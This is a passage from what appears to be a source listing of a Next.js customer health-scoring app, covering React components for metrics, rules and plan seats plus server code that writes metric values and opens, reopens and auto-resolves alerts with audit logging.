      {m.format === "currency" && <span className="pointer-events-none absolute left-2 top-1.5 text-sm text-slate-400">$</span>}
      <input name={name} type="number" step="any" defaultValue={defaultValue} className={`${className} ${m.format === "currency" ? "pl-5" : ""} ${m.format === "percent" ? "pr-6" : ""}`} disabled={!m.editable} />
      {m.format === "percent" && <span className="pointer-events-none absolute right-2 top-1.5 text-sm text-slate-400">%</span>}
    </div>
  );
}
```

### components/metric-row.tsx

41 lines

```tsx
"use client";
import { useState } from "react";
import { ActionForm, Submit, ConfirmSubmit } from "./forms";
import { MetricFields } from "./metric-form";
import { deleteMetricAction, moveMetricAction, updateMetricAction } from "@/app/actions/config";
import { FORMAT_LABEL } from "@/lib/metric-utils";
import { categoryLabel } from "@/lib/categories";
import type { MetricFormat } from "@/lib/types";

export function MetricRow({ m, used }: { m: { id: number; name: string; kind: string; format: MetricFormat; direction: string; editable_by: string; options: string[]; description: string; values: number; category: string }; used: number }) {
  const [edit, setEdit] = useState(false);
  return (
    <div className="border-b border-slate-100 py-3">
      <div className="flex flex-wrap items-center gap-3">
        <div className="flex flex-col">
          <form action={moveMetricAction.bind(null, m.id, -1)}><button className="text-xs text-slate-400 hover:text-slate-700">▲</button></form>
          <form action={moveMetricAction.bind(null, m.id, 1)}><button className="text-xs text-slate-400 hover:text-slate-700">▼</button></form>
        </div>
        <div className="min-w-48 flex-1">
          <div className="font-medium">{m.name}</div>
          <div className="text-xs text-slate-500">{m.description}</div>
        </div>
        <div className="text-xs text-slate-600 w-36">{FORMAT_LABEL[m.format]}{m.options.length ? <div className="text-slate-400">{m.options.join(" / ")}</div> : null}</div>
        <div className="text-xs w-24 capitalize">{m.kind}</div>
        <div className="text-xs w-24"><span className="rounded bg-indigo-50 px-1.5 py-0.5 font-medium text-indigo-700">{categoryLabel(m.category)}</span></div>
        <div className="text-xs w-28">{m.direction === "higher" ? "↑ Higher better" : "↓ Lower better"}</div>
        <div className="text-xs w-36">{m.editable_by === "csm" ? "CSM & Manager" : "Import / Admin only"}</div>
        <div className="text-xs w-28 text-slate-400">{m.values} values · {used} rules</div>
        <button className="btn-ghost" onClick={() => setEdit(!edit)}>{edit ? "Close" : "Edit"}</button>
        <ActionForm action={deleteMetricAction.bind(null, m.id)}><ConfirmSubmit className="btn-ghost text-rose-600">Delete</ConfirmSubmit></ActionForm>
      </div>
      {edit && (
        <ActionForm action={updateMetricAction.bind(null, m.id)} className="mt-3 rounded-md bg-slate-50 p-4">
          <MetricFields d={m} />
          <p className="mt-2 text-xs text-slate-500">Changing between numeric and non-numeric formats clears stored values for this metric.</p>
          <div className="mt-3"><Submit>Save metric</Submit></div>
        </ActionForm>
      )}
    </div>
  );
}
```

### components/nav-link.tsx

16 lines

```tsx
"use client";
import Link from "next/link";
import { usePathname } from "next/navigation";

export function NavLink({ href, children, exact = false }: { href: string; children: React.ReactNode; exact?: boolean }) {
  const p = usePathname();
  const active = exact ? p === href : p === href || p.startsWith(href + "/");
  return (
    <Link
      href={href}
      className={`block rounded-md px-3 py-1.5 text-sm ${active ? "bg-indigo-600/10 font-semibold text-indigo-700" : "text-slate-600 hover:bg-slate-100"}`}
    >
      {children}
    </Link>
  );
}
```

### components/plan-seat-fields.tsx

41 lines

```tsx
"use client";

import { useEffect, useRef, useState } from "react";
import { PLAN_SEATS, planRangeLabel } from "@/lib/plans";

/** OBS-0007: plan tier + seat limit. Picking a tier sets the seat limit to that tier's minimum. */
export function PlanSeatFields({
  plans, plan, seats, seatsUsed, idPrefix = "plan",
}: { plans: readonly string[]; plan: string; seats: number; seatsUsed?: number; idPrefix?: string }) {
  const [tier, setTier] = useState(plan);
  const [value, setValue] = useState(String(seats));
  const input = useRef<HTMLInputElement>(null);
  useEffect(() => {
    // follow ActionForm's reset() after a successful submit
    const f = input.current?.form;
    if (!f) return;
    const onReset = () => { setTier(plan); setValue(String(seats)); };
    f.addEventListener("reset", onReset);
    return () => f.removeEventListener("reset", onReset);
  }, [plan, seats]);
  const r = PLAN_SEATS[tier];
  const n = Number(value);
  const over = seatsUsed != null && Number.isFinite(n) && n > 0 && seatsUsed > n;
  return (
    <>
      <div>
        <label className="label" htmlFor={`${idPrefix}-tier`}>Plan tier</label>
        <select id={`${idPrefix}-tier`} name="plan_tier" value={tier} className="input"
          onChange={(e) => { const p = e.target.value; setTier(p); if (PLAN_SEATS[p]) setValue(String(PLAN_SEATS[p][0])); }}>
          {plans.map((p) => <option key={p} value={p}>{p}{planRangeLabel(p) ? ` (${planRangeLabel(p)})` : ""}</option>)}
        </select>
      </div>
      <div>
        <label className="label" htmlFor={`${idPrefix}-seats`}>Seat limit{seatsUsed != null ? ` (used: ${seatsUsed})` : ""}</label>
        <input ref={input} id={`${idPrefix}-seats`} name="seat_limit" type="number" required className="input"
          min={r?.[0] ?? 1} max={r?.[1] ?? 100000} value={value} onChange={(e) => setValue(e.target.value)} />
        {over && <p className="mt-1 text-xs text-amber-700">{seatsUsed} users are active: no one new can be added or re-enabled until it drops to {n}.</p>}
      </div>
    </>
  );
}
```

### components/print-button.tsx

21 lines

```tsx
"use client";

/** Opens the browser's print dialog ("Save as PDF"); print CSS hides the app chrome. */
export function PrintButton({ fileName, children = "Export to PDF" }: { fileName: string; children?: React.ReactNode }) {
  return (
    <button
      type="button"
      className="btn-primary"
      onClick={() => {
        const prev = document.title;
        document.title = fileName; // becomes the suggested PDF file name
        const restore = () => { document.title = prev; window.removeEventListener("afterprint", restore); };
        window.addEventListener("afterprint", restore);
        window.print();
      }}
    >
      <svg viewBox="0 0 16 16" className="h-4 w-4" fill="currentColor" aria-hidden="true"><path d="M4 1.5A1.5 1.5 0 0 1 5.5 0h5A1.5 1.5 0 0 1 12 1.5V4h1.5A2.5 2.5 0 0 1 16 6.5v4a1.5 1.5 0 0 1-1.5 1.5H12v2.5a1.5 1.5 0 0 1-1.5 1.5h-5A1.5 1.5 0 0 1 4 14.5V12H1.5A1.5 1.5 0 0 1 0 10.5v-4A2.5 2.5 0 0 1 2.5 4H4zM5.5 1a.5.5 0 0 0-.5.5V4h6V1.5a.5.5 0 0 0-.5-.5zM5 9.5v5a.5.5 0 0 0 .5.5h5a.5.5 0 0 0 .5-.5v-5z" /></svg>
      {children}
    </button>
  );
}
```

### components/rule-builder.tsx

181 lines

```tsx
"use client";
import { useState, useTransition } from "react";
import { useRouter } from "next/navigation";
import { saveRuleAction } from "@/app/actions/config";
import { comparatorsFor, isNumericFormat } from "@/lib/metric-utils";
import type { Comparator, ConditionNode, MetricFormat } from "@/lib/types";

export interface RBMetric { id: number; name: string; format: MetricFormat; options: string[] }
type Group = Extract<ConditionNode, { type: "group" }>;
type Cond = Extract<ConditionNode, { type: "cond" }>;

const UNIT: Partial<Record<MetricFormat, string>> = { percent: "%", currency: "$" };

function defaultCond(metrics: RBMetric[]): Cond {
  const m = metrics[0];
  return { type: "cond", metricId: m?.id ?? 0, cmp: m && isNumericFormat(m.format) ? "<" : "==", value: m ? defaultValue(m) : "" };
}
function defaultValue(m: RBMetric) {
  return m.format === "picklist" ? m.options[0] ?? "" : m.format === "boolean" ? "No" : "";
}

function CondEditor({ c, metrics, onChange, onRemove }: { c: Cond; metrics: RBMetric[]; onChange: (c: Cond) => void; onRemove: () => void }) {
  const m = metrics.find((x) => x.id === c.metricId);
  const renderValue = (v: string, k: "value" | "value2") => {
    if (!m) return null;
    if (m.format === "picklist")
      return <select className="input w-40" value={v} onChange={(e) => onChange({ ...c, [k]: e.target.value })}>{m.options.map((o) => <option key={o}>{o}</option>)}</select>;
    if (m.format === "boolean")
      return <select className="input w-24" value={v} onChange={(e) => onChange({ ...c, [k]: e.target.value })}><option>Yes</option><option>No</option></select>;
    return (
      <div className="flex items-center gap-1">
        {m.format === "currency" && <span className="text-sm text-slate-400">$</span>}
        <input type="number" step="any" className="input w-28" value={v} onChange={(e) => onChange({ ...c, [k]: e.target.value })} />
        {m.format === "percent" && <span className="text-sm text-slate-400">%</span>}
      </div>
    );
  };
  return (
    <div className="flex flex-wrap items-center gap-2 rounded-md border border-slate-200 bg-white p-2">
      <span className="text-xs font-semibold text-slate-400">IF</span>
      <select className="input w-56" value={c.metricId} onChange={(e) => {
        const nm = metrics.find((x) => x.id === Number(e.target.value))!;
        onChange({ type: "cond", metricId: nm.id, cmp: comparatorsFor(nm.format)[0] === "<" ? "<" : "==", value: defaultValue(nm) });
      }}>
        {!m && <option value={c.metricId}>[deleted metric]</option>}
        {metrics.map((x) => <option key={x.id} value={x.id}>{x.name}{UNIT[x.format] ? ` (${UNIT[x.format]})` : ""}</option>)}
      </select>
      <select className="input w-28" value={c.cmp} onChange={(e) => onChange({ ...c, cmp: e.target.value as Comparator, value2: e.target.value === "between" ? c.value2 ?? "" : undefined })}>
        {(m ? comparatorsFor(m.format) : (["=="] as Comparator[])).map((o) => <option key={o} value={o}>{o}</option>)}
      </select>
      {renderValue(c.value, "value")}
      {c.cmp === "between" && <><span className="text-xs text-slate-500">and</span>{renderValue(c.value2 ?? "", "value2")}</>}
      <button type="button" className="ml-auto text-xs text-rose-600 hover:underline" onClick={onRemove}>remove</button>
    </div>
  );
}

function GroupEditor({ g, metrics, onChange, onRemove, depth }: { g: Group; metrics: RBMetric[]; onChange: (g: Group) => void; onRemove?: () => void; depth: number }) {
  const set = (i: number, n: ConditionNode) => onChange({ ...g, children: g.children.map((c, j) => (j === i ? n : c)) });
  const del = (i: number) => onChange({ ...g, children: g.children.filter((_, j) => j !== i) });
  return (
    <div className={`space-y-2 rounded-lg border p-3 ${depth % 2 ? "border-indigo-200 bg-indigo-50/40" : "border-slate-200 bg-slate-50"}`}>
      <div className="flex items-center gap-2">
        <span className="text-xs text-slate-500">Match</span>
        <div className="inline-flex overflow-hidden rounded-md border border-slate-300">
          {(["AND", "OR"] as const).map((op) => (
            <button key={op} type="button" onClick={() => onChange({ ...g, op })}
              className={`px-3 py-1 text-xs font-semibold ${g.op === op ? "bg-indigo-600 text-white" : "bg-white text-slate-600"}`}>{op}</button>
          ))}
        </div>
        <span className="text-xs text-slate-500">{g.op === "AND" ? "all of the following" : "any of the following"}</span>
        {onRemove && <button type="button" className="ml-auto text-xs text-rose-600 hover:underline" onClick={onRemove}>remove group</button>}
      </div>
      {g.children.map((c, i) => (
        <div key={i}>
          {i > 0 && <div className="py-0.5 pl-2 text-[11px] font-bold text-indigo-600">{g.op}</div>}
          {c.type === "group"
            ? <GroupEditor g={c} metrics={metrics} depth={depth + 1} onChange={(n) => set(i, n)} onRemove={() => del(i)} />
            : <CondEditor c={c} metrics={metrics} onChange={(n) => set(i, n)} onRemove={() => del(i)} />}
        </div>
      ))}
      <div className="flex gap-3 pt-1">
        <button type="button" className="text-xs font-medium text-indigo-600 hover:underline" onClick={() => onChange({ ...g, children: [...g.children, defaultCond(metrics)] })}>+ condition</button>
        {depth < 4 && <button type="button" className="text-xs font-medium text-indigo-600 hover:underline" onClick={() => onChange({ ...g, children: [...g.children, { type: "group", op: g.op === "AND" ? "OR" : "AND", children: [defaultCond(metrics)] }] })}>+ nested group</button>}
      </div>
    </div>
  );
}

export interface RuleEditorRule {
  id: number; name: string; points: number; flag: "none" | "yellow" | "red"; active: boolean; condition: ConditionNode;
  recommendation?: string; raise_alert?: boolean; kind?: "metric" | "score_drop"; drop_points?: number | null; lookback_days?: number | null;
}

export function RuleEditor({
  metrics, rule, onDone,
}: {
  metrics: RBMetric[];
  rule?: RuleEditorRule;
  onDone?: () => void;
}) {
  const router = useRouter();
  const [kind, setKind] = useState<"metric" | "score_drop">(rule?.kind ?? "metric");
  const [name, setName] = useState(rule?.name ?? "");
  const [points, setPoints] = useState(String(rule?.points ?? -10));
  const [flag, setFlag] = useState(rule?.flag ?? "none");
  const [active, setActive] = useState(rule?.active ?? true);
  const [recommendation, setRecommendation] = useState(rule?.recommendation ?? "");
  const [raiseAlert, setRaiseAlert] = useState(rule?.raise_alert ?? (rule ? rule.flag !== "none" : false));
  const [dropPoints, setDropPoints] = useState(String(rule?.drop_points ?? 20));
  const [lookback, setLookback] = useState(String(rule?.lookback_days ?? 7));
  const emptyRoot = (): Group => ({ type: "group", op: "AND", children: [defaultCond(metrics)] });
  const root: Group = rule?.condition.type === "group" && rule.condition.children.length ? rule.condition
    : rule && rule.condition.type === "cond" ? { type: "group", op: "AND", children: [rule.condition] } : emptyRoot();
  const [cond, setCond] = useState<Group>(root);
  const [msg, setMsg] = useState<{ ok?: string; error?: string } | null>(null);
  const [pending, start] = useTransition();
  const drop = kind === "score_drop";

  if (metrics.length === 0 && !drop) return <p className="muted">Define metrics in the Metric Registry first.</p>;

  const flagName = flag === "red" ? "Red" : "Amber";
  return (
    <div className="space-y-3">
      <div className="flex flex-wrap items-center gap-2" role="radiogroup" aria-label="Rule type">
        <span className="text-xs text-slate-500">Rule type</span>
        <div className="inline-flex overflow-hidden rounded-md border border-slate-300">
          {([["metric", "Metric rule"], ["score_drop", "Score drop (trend alert)"]] as const).map(([k, l]) => (
            <button key={k} type="button" role="radio" aria-checked={kind === k} onClick={() => setKind(k)}
              className={`px-3 py-1 text-xs font-semibold ${kind === k ? "bg-indigo-600 text-white" : "bg-white text-slate-600"}`}>{l}</button>
          ))}
        </div>
        <span className="text-xs text-slate-400">{drop ? "Watches the health score itself; gives no points." : "Adds or deducts points when metric values match."}</span>
      </div>
      <div className="grid gap-3 md:grid-cols-6">
        <div className="md:col-span-3"><label className="label">Rule name</label><input className="input" required value={name} onChange={(e) => setName(e.target.value)} placeholder={drop ? "e.g. Sharp health drop" : "e.g. Renewal at risk"} /></div>
        {!drop && <div><label className="label">Points (− deduct / + add)</label><input type="number" className="input" required value={points} onChange={(e) => setPoints(e.target.value)} /></div>}
        <div><label className="label">Flag</label>
          <select className="input" value={flag} onChange={(e) => {
            const f = e.target.value as typeof flag;
            if (flag === "none" && f !== "none") setRaiseAlert(true); // choosing a flag turns alerts on (can be unticked)
            setFlag(f);
          }}><option value="none">No flag</option><option value="yellow">Flag Amber</option><option value="red">Flag Red</option></select></div>
        <div className="flex items-end pb-2"><label className="flex items-center gap-2 text-sm"><input type="checkbox" checked={active} onChange={(e) => setActive(e.target.checked)} /> Active</label></div>
      </div>
      {drop ? (
        <div className="flex flex-wrap items-center gap-2 rounded-lg border border-slate-200 bg-slate-50 p-3 text-sm">
          <span>Alert when health drops by at least</span>
          <input type="number" min={1} max={100} step={1} aria-label="Points dropped" className="input w-20" value={dropPoints} onChange={(e) => setDropPoints(e.target.value)} />
          <span>points within</span>
          <input type="number" min={1} max={365} step={1} aria-label="Days" className="input w-20" value={lookback} onChange={(e) => setLookback(e.target.value)} />
          <span>days</span>
          <span className="w-full text-xs text-slate-500">Compared with the highest score the account had in that period. The flag (if any) sets the status while the drop lasts; no points are added or deducted.</span>
        </div>
      ) : <GroupEditor g={cond} metrics={metrics} onChange={setCond} depth={0} />}
      <div>
        <label className="label">Recommended action <span className="font-normal text-slate-400">(optional, shown to the account owner when the rule fires)</span></label>
        <textarea className="input" rows={2} maxLength={500} value={recommendation} onChange={(e) => setRecommendation(e.target.value)}
          placeholder={drop ? "e.g. Investigate adoption and support issues; schedule a recovery call within 48 hours." : "e.g. Schedule a recovery call with the executive sponsor within 7 days."} />
      </div>
      <label className="flex items-center gap-2 text-sm"><input type="checkbox" checked={drop || raiseAlert} disabled={drop} onChange={(e) => setRaiseAlert(e.target.checked)} /> Raise an alert when this rule fires
        <span className="text-xs text-slate-400">{drop ? "(always on for score drops)" : "(someone must acknowledge and resolve it; it closes by itself when the rule stops firing)"}</span></label>
      <div className="flex items-center gap-3">
        <button type="button" className="btn-primary" disabled={pending} onClick={() => start(async () => {
          const r = await saveRuleAction(rule?.id ?? null, drop
            ? { kind, name, points: 0, flag, active, condition: { type: "group", op: "AND", children: [] }, recommendation, raise_alert: true, drop_points: Number(dropPoints), lookback_days: Number(lookback) }
            : { kind, name, points: Number(points), flag, active, condition: cond, recommendation, raise_alert: raiseAlert });
          setMsg(r);
          if (r?.ok) {
            router.refresh();
            if (!rule) { setName(""); setPoints("-10"); setFlag("none"); setRecommendation(""); setRaiseAlert(false); setCond(emptyRoot()); setKind("metric"); }
            onDone?.();
          }
        })}>{pending ? "Saving…" : rule ? "Save rule" : "Add rule"}</button>
        <span className="text-xs text-slate-500">→ {drop ? `alert when health falls ${dropPoints || "?"}+ points in ${lookback || "?"} days` : `${Number(points) > 0 ? "+" : ""}${points || 0} points`}{flag !== "none" ? ` & Flag ${flagName}` : ""}</span>
        {msg?.error && <span className="text-sm text-rose-600">{msg.error}</span>}
        {msg?.ok && <span className="text-sm text-emerald-700">{msg.ok}</span>}
      </div>
    </div>
  );
}
```

### components/rule-row.tsx

30 lines

```tsx
"use client";
import { useState } from "react";
import { RuleEditor, type RBMetric, type RuleEditorRule } from "./rule-builder";
import { ConfirmSubmit } from "./forms";
import { deleteRuleAction, toggleRuleAction } from "@/app/actions/config";

export function RuleRow({ metrics, rule, text, hits }: {
  metrics: RBMetric[]; text: string; hits: number;
  rule: RuleEditorRule & { recommendation: string; raise_alert: boolean };
}) {
  const [edit, setEdit] = useState(false);
  return (
    <div className={`border-b border-slate-100 py-3 ${rule.active ? "" : "opacity-60"}`}>
      <div className="flex flex-wrap items-start gap-3">
        <div className="min-w-0 flex-1">
          <div className="font-medium">{rule.name} {!rule.active && <span className="text-xs text-slate-500">(inactive)</span>}</div>
          {rule.kind === "score_drop" ? (
            <div className="mt-0.5 font-mono text-xs text-slate-600"><span className="mr-1 rounded bg-indigo-50 px-1 font-sans font-semibold text-indigo-700">Score drop</span>IF health drops by ≥ {rule.drop_points} points within {rule.lookback_days} days → alert{rule.flag !== "none" && <> &amp; Flag {rule.flag === "red" ? "Red" : "Amber"}</>} (no points)</div>
          ) : <div className="mt-0.5 font-mono text-xs text-slate-600">IF {text} → <span className={rule.points < 0 ? "text-rose-600" : "text-emerald-600"}>{rule.points > 0 ? "+" : ""}{rule.points} pts</span>{rule.flag !== "none" && <> &amp; Flag {rule.flag === "red" ? "Red" : "Amber"}</>}{rule.raise_alert && <> &amp; <span className="font-semibold text-indigo-700">alert</span></>}</div>}
          {rule.recommendation && <div className="mt-1 text-xs text-slate-600"><span className="font-semibold text-indigo-700">Recommended action:</span> {rule.recommendation}</div>}
        </div>
        <span className="text-xs text-slate-400">fires on {hits} account(s)</span>
        <button className="btn-ghost" onClick={() => setEdit(!edit)}>{edit ? "Close" : "Edit"}</button>
        <form action={toggleRuleAction.bind(null, rule.id)}><button className="btn-ghost">{rule.active ? "Deactivate" : "Activate"}</button></form>
        <form action={deleteRuleAction.bind(null, rule.id)}><ConfirmSubmit className="btn-ghost text-rose-600">Delete</ConfirmSubmit></form>
      </div>
      {edit && <div className="mt-3"><RuleEditor metrics={metrics} rule={rule} onDone={() => setEdit(false)} /></div>}
    </div>
  );
}
```

### components/ui.tsx

54 lines

```tsx
import type { Status } from "@/lib/types";
import { statusLabel } from "@/lib/status";
import { APP_TIME_ZONE } from "@/lib/dates";

export function StatusBadge({ status, score }: { status: Status | null; score?: number | null }) {
  const cls =
    status === "green" ? "bg-emerald-100 text-emerald-800 ring-emerald-600/20"
    : status === "yellow" ? "bg-amber-100 text-amber-700 ring-amber-200"
    : status === "red" ? "bg-rose-100 text-rose-800 ring-rose-600/20"
    : "bg-slate-100 text-slate-600 ring-slate-500/20";
  const label = statusLabel(status);
  return (
    <span className={`inline-flex shrink-0 items-center gap-1 whitespace-nowrap rounded-full px-2 py-0.5 text-xs font-semibold ring-1 ring-inset ${cls}`}>
      <span className={`h-1.5 w-1.5 rounded-full ${status === "green" ? "bg-emerald-500" : status === "yellow" ? "bg-amber-600" : status === "red" ? "bg-rose-500" : "bg-slate-400"}`} />
      {label}
      {score != null && <span className="font-mono">· {Math.round(score)}</span>}
    </span>
  );
}

export function Pill({ children, tone = "slate" }: { children: React.ReactNode; tone?: "slate" | "indigo" | "rose" | "emerald" | "amber" }) {
  const map = {
    slate: "bg-slate-100 text-slate-700",
    indigo: "bg-indigo-50 text-indigo-700",
    rose: "bg-rose-50 text-rose-700",
    emerald: "bg-emerald-50 text-emerald-700",
    amber: "bg-amber-50 text-amber-700 ring-1 ring-inset ring-amber-200",
  } as const;
  return <span className={`inline-flex items-center rounded px-1.5 py-0.5 text-xs font-medium ${map[tone]}`}>{children}</span>;
}

export function PageHeader({ title, subtitle, actions }: { title: string; subtitle?: string; actions?: React.ReactNode }) {
  return (
    <div className="mb-5 flex flex-wrap items-end justify-between gap-3">
      <div>
        <h1 className="h1">{title}</h1>
        {subtitle && <p className="muted mt-1">{subtitle}</p>}
      </div>
      {actions && <div className="flex flex-wrap gap-2">{actions}</div>}
    </div>
  );
}

export function Empty({ children }: { children: React.ReactNode }) {
  return <div className="rounded-md border border-dashed border-slate-300 p-6 text-center text-sm text-slate-500">{children}</div>;
}

export function fmtDate(s: string | null | undefined) {
  if (!s) return "—";
  const d = new Date(s.includes("T") || s.length <= 10 ? s : s.replace(" ", "T") + "Z");
  if (isNaN(d.getTime())) return s;
  return s.length <= 10 ? d.toLocaleDateString("en-GB", { day: "2-digit", month: "short", year: "numeric", timeZone: "UTC" })
    : d.toLocaleString("en-GB", { day: "2-digit", month: "short", year: "numeric", hour: "2-digit", minute: "2-digit", timeZone: APP_TIME_ZONE }); // times in India time, wherever the server runs
}
```

## Part 4: lib/

### lib/accounts.ts

41 lines

```ts
import "server-only";
import { db } from "./db";
import { formatMetricValue, parseMetricInput, type StoredValue } from "./metric-utils";
import type { TenantCtx } from "./auth";
import type { Metric } from "./types";

export function tenantMetrics(tenantId: number): Metric[] {
  return db().prepare("SELECT * FROM metrics WHERE tenant_id = ? ORDER BY sort_order, id").all(tenantId) as Metric[];
}

export function canEditMetric(ctx: TenantCtx, m: Metric) {
  return ctx.isAdmin || m.editable_by === "csm";
}

/**
 * Writes one metric value; returns a human-readable change string if it changed, else null.
 * Caller must have checked tenant/visibility/permissions.
 */
export function writeMetricValue(
  tenantId: number, accountId: number, m: Metric, input: unknown, userId: number | null, source: "manual" | "import", formatted?: string
): string | null {
  const parsed: StoredValue | null = parseMetricInput(m, input, formatted);
  const prev = db().prepare("SELECT value_num, value_text FROM metric_values WHERE account_id = ? AND metric_id = ?").get(accountId, m.id) as StoredValue | undefined;
  const same = (prev ?? null) === null ? parsed === null : !!parsed && prev!.value_num === parsed.value_num && prev!.value_text === parsed.value_text;
  if (same) {
    // still refresh the timestamp so "stale" tracking reflects a confirmed value
    if (parsed) db().prepare("UPDATE metric_values SET updated_at = datetime('now'), updated_by = ?, source = ? WHERE account_id = ? AND metric_id = ?").run(userId, source, accountId, m.id);
    return null;
  }
  if (!parsed) {
    db().prepare("DELETE FROM metric_values WHERE account_id = ? AND metric_id = ?").run(accountId, m.id);
  } else {
    db().prepare(
      `INSERT INTO metric_values (tenant_id, account_id, metric_id, value_num, value_text, source, updated_by, updated_at)
       VALUES (?,?,?,?,?,?,?,datetime('now'))
       ON CONFLICT(account_id, metric_id) DO UPDATE SET value_num = excluded.value_num, value_text = excluded.value_text,
         source = excluded.source, updated_by = excluded.updated_by, updated_at = excluded.updated_at`
    ).run(tenantId, accountId, m.id, parsed.value_num, parsed.value_text, source, userId);
  }
  return `${m.name}: ${formatMetricValue(m, prev ?? null)} → ${formatMetricValue(m, parsed)}`;
}
```

### lib/alert-shared.ts

46 lines

```ts
// Shared (client + server): alert workflow vocabulary.

export type AlertStatus = "open" | "acknowledged" | "resolved" | "suppressed";
export type AlertSeverity = "red" | "yellow" | "info";
export type AlertKind = "rule" | "score_drop";

export interface Alert {
  id: number; tenant_id: number; account_id: number; rule_id: number | null; rule_name: string;
  kind: AlertKind; severity: AlertSeverity; status: AlertStatus; trigger_summary: string; recommendation: string;
  category: string | null; opened_at: string;
  acknowledged_at: string | null; acknowledged_by: number | null;
  resolved_at: string | null; resolved_by: number | null; resolution_type: string | null; resolution_notes: string | null;
  suppressed_at: string | null; suppressed_by: number | null; suppression_reason: string | null; suppression_notes: string | null;
  suppressed_until: string | null; auto_closed: number; updated_at: string;
}

export const ALERT_STATUS_LABEL: Record<AlertStatus, string> = { open: "Open", acknowledged: "Acknowledged", resolved: "Resolved", suppressed: "Suppressed" };
/** "yellow" is shown as Amber everywhere, like account status */
export const SEVERITY_LABEL: Record<AlertSeverity, string> = { red: "Red", yellow: "Amber", info: "Info" };
export const KIND_LABEL: Record<AlertKind, string> = { rule: "Rule", score_drop: "Score drop" };
/** open + acknowledged: somebody still has to act */
export const ACTIVE_STATUSES: AlertStatus[] = ["open", "acknowledged"];

/** Closing an alert needs one of these, plus notes. */
export const RESOLUTION_TYPES = ["Recovered", "Customer churned", "False positive", "Data corrected", "Other"] as const;
/** Written by the system when the rule stops firing (never offered to people). */
export const AUTO_RESOLUTION = "Cleared automatically";
/** Suppressing an alert needs one of these, plus notes; an end date is optional. */
export const SUPPRESS_REASONS = ["Known issue", "Planned change", "Data delay", "Not relevant", "Other"] as const;
/** Longest notes on resolve / suppress. */
export const ALERT_NOTES_MAX = 2000;
/** Furthest a suppression may run. */
export const SUPPRESS_MAX_DAYS = 365;

/** severity filter value (amber accepted for yellow) -> stored value */
export function severityFromParam(p: string | null | undefined): AlertSeverity | null {
  const v = (p ?? "").toLowerCase();
  if (v === "amber" || v === "yellow") return "yellow";
  return v === "red" || v === "info" ? v : null;
}

/** whole days since a stored UTC timestamp ("YYYY-MM-DD HH:MM:SS") */
export function ageDays(ts: string, now = Date.now()): number {
  const t = Date.parse(ts.includes("T") ? ts : ts.replace(" ", "T") + "Z");
  return Number.isFinite(t) ? Math.max(0, Math.floor((now - t) / 864e5)) : 0;
}
```

### lib/alerts.ts

127 lines

```ts
import "server-only";
import { db } from "./db";
import { accountScope } from "./scope";
import { buSubtreeSql } from "./bu";
import { todayIn } from "./dates";
import { isMetricCategory } from "./categories";
import { ACTIVE_STATUSES, AUTO_RESOLUTION, severityFromParam, type Alert, type AlertKind, type AlertSeverity } from "./alert-shared";
import type { TenantCtx } from "./auth";

/** One reason to have an alert open right now (a rule with raise_alert that fires, or a score drop). */
export interface AlertTrigger {
  ruleId: number; ruleName: string; kind: AlertKind; severity: AlertSeverity;
  summary: string; recommendation: string; category: string | null;
}

function systemAudit(tenantId: number, accountId: number, action: string, details: Record<string, unknown>) {
  db().prepare(
    `INSERT INTO audit_log (scope, tenant_id, account_id, actor_id, actor_email, via_impersonation, action, details)
     VALUES ('company', ?, ?, NULL, 'system', 0, ?, ?)`
  ).run(tenantId, accountId, action, JSON.stringify(details));
}

/**
 * Brings an account's alerts in line with what fires now. Called by scoring (lib/scoring.ts persist) inside
 * the same transaction as the new score, so it also runs in the time-sliced rescoring.
 * - a trigger with no open/acknowledged alert opens one, unless a suppression is still running
 *   (no end date = suppressed until the rule stops firing; with an end date = up to and including that day)
 * - a suppression that has ended while the rule still fires reopens that alert
 * - an open, acknowledged or suppressed alert whose rule no longer fires (or was deleted, deactivated, or had
 *   alerts turned off) is resolved automatically ("Cleared automatically")
 * `firedRuleIds`: every rule that fired, with or without raise_alert (to explain an automatic close).
 */
export function syncAlerts(tenantId: number, accountId: number, triggers: AlertTrigger[], firedRuleIds: Set<number>) {
  const rows = db().prepare(
    "SELECT * FROM alerts WHERE tenant_id = ? AND account_id = ? AND status IN ('open','acknowledged','suppressed') ORDER BY id"
  ).all(tenantId, accountId) as Alert[];
  if (!rows.length && !triggers.length) return;
  const today = todayIn();
  const firing = new Set(triggers.map((t) => t.ruleId));
  for (const tr of triggers) {
    const mine = rows.filter((r) => r.rule_id === tr.ruleId);
    if (mine.some((r) => r.status === "open" || r.status === "acknowledged")) continue;
    const sup = mine.find((r) => r.status === "suppressed");
    if (sup && (sup.suppressed_until == null || sup.suppressed_until >= today)) continue;
    if (sup) {
      db().prepare("UPDATE alerts SET status = 'open', trigger_summary = ?, severity = ?, updated_at = datetime('now') WHERE id = ?")
        .run(tr.summary, tr.severity, sup.id);
      systemAudit(tenantId, accountId, "alert.reopen", { alert: sup.id, rule: tr.ruleName, reason: `suppression ended ${sup.suppressed_until}`, summary: tr.summary });
      continue;
    }
    const id = Number(db().prepare(
      `INSERT INTO alerts (tenant_id, account_id, rule_id, rule_name, kind, severity, status, trigger_summary, recommendation, category)
       VALUES (?, ?, ?, ?, ?, ?, 'open', ?, ?, ?)`
    ).run(tenantId, accountId, tr.ruleId, tr.ruleName, tr.kind, tr.severity, tr.summary, tr.recommendation, isMetricCategory(tr.category) ? tr.category : null).lastInsertRowid);
    systemAudit(tenantId, accountId, "alert.open", { alert: id, rule: tr.ruleName, kind: tr.kind, severity: tr.severity, summary: tr.summary });
  }
  for (const r of rows) {
    if (r.rule_id != null && firing.has(r.rule_id)) continue;
    const ruleRow = r.rule_id != null ? db().prepare("SELECT active FROM rules WHERE id = ? AND tenant_id = ?").get(r.rule_id, tenantId) as { active: number } | undefined : undefined;
    const why = !ruleRow || !ruleRow.active ? "The rule was deleted or deactivated."
      : firedRuleIds.has(r.rule_id!) ? "Alerts were turned off for this rule."
      : r.kind === "score_drop" ? "The health score is no longer down by the set amount." : "The rule no longer fires.";
    db().prepare(
      `UPDATE alerts SET status = 'resolved', resolved_at = datetime('now'), resolved_by = NULL, resolution_type = ?, resolution_notes = ?,
         auto_closed = 1, updated_at = datetime('now') WHERE id = ?`
    ).run(AUTO_RESOLUTION, why, r.id);
    systemAudit(tenantId, accountId, "alert.auto_resolve", { alert: r.id, rule: r.rule_name, was: r.status, why });
  }
}

export type AlertRow = Alert & {
  account_name: string; owner_id: number | null; owner_name: string | null; bu_id: number | null; bu_name: string | null;
  acknowledged_name: string | null; resolved_name: string | null; suppressed_name: string | null;
};

export interface AlertFilters { status?: string; severity?: string; owner?: string; bu?: string; category?: string; kind?: string; account?: number }

